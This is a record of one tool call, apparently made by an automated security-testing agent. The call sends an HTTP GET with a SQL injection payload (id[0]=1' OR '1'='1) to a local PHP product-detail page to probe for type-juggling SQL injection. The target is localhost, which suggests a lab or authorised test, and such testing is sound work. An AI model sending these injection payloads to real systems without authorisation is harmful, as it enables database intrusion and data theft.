# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_product_detail.php id parameter is vulnerable to SQL injection by sending array payload with SQL injection inside array element","directly_call_identifier":"exploit_php_type_juggling_sqli","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"id[0]=1' OR '1'='1\u0026id[1]=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

